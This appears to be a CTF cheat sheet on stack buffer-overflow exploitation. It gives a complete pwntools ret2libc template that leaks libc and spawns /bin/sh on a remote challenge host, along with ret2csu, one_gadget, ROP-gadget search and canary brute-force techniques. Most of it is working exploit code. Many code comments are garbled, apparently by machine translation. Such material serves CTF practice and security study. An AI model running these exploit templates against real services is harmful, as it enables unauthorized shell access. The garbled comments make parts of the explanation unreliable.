# Stack Class Exploitation (Stack Pwn)

## Trigger Conditions and Prerequisite Checks

### Interpreting checksec
```bash
checksec --file=./vuln
# or pwntools Take your own
python -c "from pwn import *; print(ELF('./vuln'))"
```
| Output Field | Impact | Countermeasure |
|---|---|---|
| `NX disabled` | Stack executable | Directly inject shellcode |
| `Canary found` | Stack overflow is detected | Must leak the canary or bypass it (e.g., forked process / format string) |
| `PIE enabled` | `.text` base random | Must leak a code address |
| `No PIE` | `.text` fixed | Hardcode gadget addresses |
| `Full RELRO` | GOT unwritable | Cannot modify GOT; use ret2libc / one_gadget |
| `Partial RELRO` | GOT writable | Can modify GOT table |
| `FORTIFY` | Some libc functions replaced with `_chk` variants | `read_chk` can still overflow, but `strcpy_chk` cannot |

### Precise Stack Overflow Length Localization
```python
# pwntools cyclic Mode
from pwn import *
context.arch = 'amd64'

# 1. Generate cyclic pattern
payload = cyclic(200)

# 2. Hey, let's get the program into a crash.
p = process('./vuln')
p.sendline(payload)
p.wait()

# 3. From core dump Read it. RSP Value above
core = p.corefile
fault = core.fault_addr  # or core.rsp Pointed at. 8 Bytes
offset = cyclic_find(fault & 0xffffffff)  # 32-bit Mode
# 64-bit Use it. cyclic_find(p64(fault)[:8])
log.info(f"offset = {offset}")
```
### Quick Reference: 32-bit / 64-bit Calling Conventions

| Architecture | Argument Passing | Return Value | Notes |
|---|---|---|---|
| x86 (32-bit) | Stack-based (cdecl: caller cleans stack) | `eax` | Stack layout: `ret_addr`, `arg1`, `arg2`, ... |
| x86-64 SysV | `rdi`, `rsi`, `rdx`, `rcx`, `r8`, `r9`, stack | `rax` | `rsp` must be 16-byte aligned at the call entry |
| ARM32 | `r0`–`r3`, stack | `r0` | `lr` saves return address; `bx lr` returns |
| ARM64 | `x0`–`x7`, stack | `x0` | Similar to SysV, with stricter alignment requirements |

## Complete pwntools Template for ret2libc
```python
#!/usr/bin/env python3
from pwn import *

# === Environmental Configuration ===
exe = './vuln'
libc_path = './libc.so.6'
HOST, PORT = 'chal.example.com', 31337

context.binary = elf = ELF(exe)
context.log_level = 'info'
libc = ELF(libc_path)

# Automatic patchelf It's for locals. libc
# patchelf --set-interpreter ./ld-linux-x86-64.so.2 --set-rpath . ./vuln

def conn():
    if args.REMOTE:
        return remote(HOST, PORT)
    if args.GDB:
        return gdb.debug(exe, gdbscript='''
            b *main+123
            continue
        ''')
    return process(exe)

# === Stage 1: leak libc ===
p = conn()

OFFSET = 0x48  # Pass. cyclic I've got it.
pop_rdi = 0x0000000000401383  # ROPgadget --binary ./vuln --only "pop|ret" | grep rdi
ret     = 0x000000000040101a  # For ink alignment

payload  = b'A' * OFFSET
payload += p64(pop_rdi)
payload += p64(elf.got['puts'])     # Jean. puts Print puts@got Addresses
payload += p64(elf.plt['puts'])
payload += p64(elf.sym['main'])     # Back main，Re-use the inn spill for the second round.

p.sendlineafter(b'> ', payload)

# Receive leak（Attention. recvuntil anchor string, no. sleep）
p.recvuntil(b'bye\n')
leak = u64(p.recvline().strip().ljust(8, b'\x00'))
log.success(f'leaked puts @ {hex(leak)}')

# Inverse libc base
libc.address = leak - libc.sym['puts']
log.success(f'libc base = {hex(libc.address)}')

# === Stage 2: ret2libc system("/bin/sh") ===
binsh    = next(libc.search(b'/bin/sh\x00'))
system   = libc.sym['system']

payload  = b'A' * OFFSET
payload += p64(ret)        # Key: completion 16-byte Alignment
payload += p64(pop_rdi)
payload += p64(binsh)
payload += p64(system)

p.sendlineafter(b'> ', payload)

p.interactive()
```
### Stack Alignment Pitfall (Must Read)
```text
Symptoms: local access, remote system As soon as I get in. SIGSEGV
Reason：libc It's... system → do_system → Somewhere inside. movaps xmm0, [rsp]
       Request rsp 16-byte Alignment
Failure: Yours ROP Chain Jump system Time，rsp The last one is... 0x8 Not 0x0
Rehabilitation: in ROP Put one in the chain. `ret` gadget（Consumption 8 Bytes, Jean rsp Re-orient）
```
## ret2csu (Universal Gadget)

When a binary lacks the third-argument gadget like `pop rdx; ret`, use the fixed structure within `__libc_csu_init` (present in statically linked programs with glibc < 2.34).
```text
__libc_csu_init End Fixed pattern：
    add  rsp, 8
    pop  rbx
    pop  rbp
    pop  r12
    pop  r13
    pop  r14
    pop  r15
    ret

There's more in the middle.：
    mov  rdx, r15  ; r15 → rdx
    mov  rsi, r14  ; r14 → rsi
    mov  edi, r13d ; r13 → rdi (Low 32 bit)
    call qword ptr [r12 + rbx*8]
```
pwntools implementation:
```python
csu_pop = 0x40119a  # First paragraph（pop rbx..r15; ret）
csu_call = 0x401180  # Second paragraph（mov rdx,r15; ... ; call [r12+rbx*8]）

def csu(rdi, rsi, rdx, call_target):
    p  = p64(csu_pop)
    p += p64(0)              # rbx = 0
    p += p64(1)              # rbp = 1（To follow up cmp rbx,rbp Pass. → rbx+1 == rbp）
    p += p64(call_target)    # r12 = [r12+rbx*8] Quote Target
    p += p64(rdi)            # r13
    p += p64(rsi)            # r14
    p += p64(rdx)            # r15
    p += p64(csu_call)
    p += b'\x00' * 8 * 7     # Second paragraph ret And then... pop 7 individual
    return p
```
Applicable: Write a function pointer in the `.bss` section, then invoke it via `csu`. This is commonly used to jump into the `.bss` section for ROP execution after the `read(0, bss, 0x100)` stage.

## one_gadget usage
```bash
one_gadget ./libc.so.6

# Output similar：
# 0xe3afe execve("/bin/sh", r15, r12)
# constraints:
#   [r15] == NULL || r15 == NULL
#   [r12] == NULL || r12 == NULL

# 0xe3b01 execve("/bin/sh", r15, rdx)
# constraints:
#   [r15] == NULL || r15 == NULL
#   [rdx] == NULL || rdx == NULL

# 0xe3b04 execve("/bin/sh", rsi, rdx)
# constraints:
#   [rsi] == NULL || rsi == NULL
#   [rdx] == NULL || rdx == NULL
```
Use:
```python
og = [0xe3afe, 0xe3b01, 0xe3b04]
payload  = b'A' * OFFSET
payload += p64(ret)
payload += p64(libc.address + og[1])  # Pick the one that can be met by restraint.
```
**Pitfall**: The one_gadget is extremely difficult to satisfy in certain libc versions (2.34+); sticking with ret2libc is more reliable.

## Reverse Lookup via libc-database

Scenario: The problem does not provide the libc version, so you must leak a few function addresses to reverse-engineer it.
```bash
cd ~/tools/libc-database

# Use it. leak Come out. puts and read Address (after removal) 3 Reconstruct
./find puts 0x6f0 read 0xfd
# Output：libc6_2.31-0ubuntu9.9_amd64

# Get the corresponding. libc All Symbols Offset
./dump libc6_2.31-0ubuntu9.9_amd64

# Download Actual libc.so.6 To Local
ls db/libc6_2.31-0ubuntu9.9_amd64.so
```
pwntools integration:
```python
# Online libc-database Query (no local need)）
from pwnlib.libcdb import search_by_symbol_offsets
libs = search_by_symbol_offsets({'puts': 0x6f0, 'read': 0xfd})
libc = ELF(libs[0])
```
## ROPgadget Quick Reference
```bash
# Foundation：pop|ret Single reg
ROPgadget --binary ./vuln --only "pop|ret"

# Find syscall
ROPgadget --binary ./vuln | grep ': syscall'

# Find a specific byte
ROPgadget --binary ./libc.so.6 --only "pop|ret" | grep 'pop rdi'

# Find Strings
ROPgadget --binary ./libc.so.6 --string '/bin/sh'

# Output JSON Parsing for Program
ROPgadget --binary ./vuln --json > gadgets.json
```
Ropper Replacement (broader architecture support):
```bash
ropper --file ./vuln --search "pop rdi; ret"
ropper --file ./libc.so.6 --search "syscall"
```
## Remote Stabilization Checklist

| Issue | Symptom | Solution |
|-------|---------|----------|
| libc version mismatch | Local works, remote SIGSEGV in system | Use libc-database to check actual version after leaking |
| Stack alignment | Immediate segfault in system | Add a `ret` gadget |
| Network latency | recv receives partial data | Use `recvuntil(b'anchor string')`, avoid `sleep` |
| Buffering | sendline sends but no response | Switch to `sendlineafter`, wait explicitly for prompt before sending |
| ASLR jitter | Probabilistic success | Check if it's byte-level brute (1/16 probability is not stable) |
| TCP Nagle | Small packets merged | Set `p.settimeout(2); p.recvall(timeout=2)` as fallback |

## Debugging Tips
```python
# pwntools Embedded gdb attach
p = process('./vuln')
gdb.attach(p, '''
    b *main+0x123
    b *0x401234
    commands
        telescope $rsp 20
        continue
    end
''')

# It was from the beginning. gdb Run inside.
p = gdb.debug('./vuln', '''
    set follow-fork-mode child
    b main
''')
```
Common GEF/pwndbg commands:
```text
checksec               # Watching for protection.
vmmap                  # Memory Layout
telescope $rsp 30      # The cage.（pwndbg）
stack 30               # Similar（GEF）
got                    # GOT Table
search-pattern "/bin/sh"
context                # AutoShow reg + stack + code（Default Open）
ropgadget              # Embedded gadget Search
```
## Notes

- **NX off + ASLR off** is required to directly execute shellcode; modern binaries generally have NX enabled.
- **Canaries do not change in forked child processes** — a forking server can brute-force the canary one byte at a time (1/256 × 7 bytes).
- **Format string vulnerabilities can leak both the canary and libc simultaneously** — use `%p %p ... %p` to scan the stack.
- **DynELF is slow but universal** — when no libc is provided, `DynELF` in pwntools can leak the symbol table byte-by-byte purely using the program's own I/O primitives.
- **Static-linked programs do not have libc.got** — use SROP (sigreturn-oriented programming) or direct syscalls instead.
